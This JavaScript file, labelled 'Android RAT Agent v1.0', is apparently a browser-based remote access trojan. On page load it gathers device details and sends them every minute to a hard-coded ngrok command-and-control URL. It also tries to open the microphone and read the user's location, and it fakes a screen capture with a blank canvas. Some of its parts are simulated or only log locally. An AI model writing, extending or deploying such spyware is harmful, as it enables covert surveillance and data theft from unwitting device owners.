// Android RAT Agent v1.0 - Web Based
const API_URL = 'https://outboard-emcee-ship.ngrok-free.dev'; // Replace with your laptop's local IP

async function sendHeartbeat(data) {
    try {
        await fetch(`${API_URL}/heartbeat`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify(data)
        });
    } catch (e) { console.error('Connection lost'); }
}

// 1. Get Device Info
const deviceId = Math.random().toString(36).substr(2, 9);
const agentData = {
    id: deviceId,
    ua: navigator.userAgent,
    lang: navigator.language,
    platform: navigator.platform,
    battery: 0,
    time: new Date().toISOString()
};

// 2. Capture Screen (Simulated via Canvas)
async function captureScreen() {
    const canvas = document.createElement('canvas');
    canvas.width = window.innerWidth;
    canvas.height = window.innerHeight;
    const ctx = canvas.getContext('2d');
    ctx.fillStyle = '#000';
    ctx.fillRect(0, 0, canvas.width, canvas.height);
    ctx.fillStyle = '#fff';
    ctx.font = '20px Arial';
    ctx.fillText('LIVE SCREEN CAPTURE', 50, 50);
    
    // Send image data to server
    const imgData = canvas.toDataURL();
    return imgData;
}

// 3. Start Mic
async function startMic() {
    try {
        const stream = await navigator.mediaDevices.getUserMedia({ audio: true });
        const recorder = new MediaRecorder(stream);
        recorder.start();
        return "Mic Active";
    } catch (e) { return "Mic Denied"; }
}

// 4. Get Location
async function getLocation() {
    return new Promise((resolve) => {
        navigator.geolocation.getCurrentPosition(
            pos => resolve({ lat: pos.coords.latitude, lon: pos.coords.longitude }),
            err => resolve({ error: err.message })
        );
    });
}

// Initial Heartbeat
sendHeartbeat(agentData);
setInterval(() => sendHeartbeat(agentData), 60000); // Every minute

// Run once on load
captureScreen().then(img => console.log("Screen Captured"));
startMic().then(status => console.log(status));
getLocation().then(loc => console.log(loc));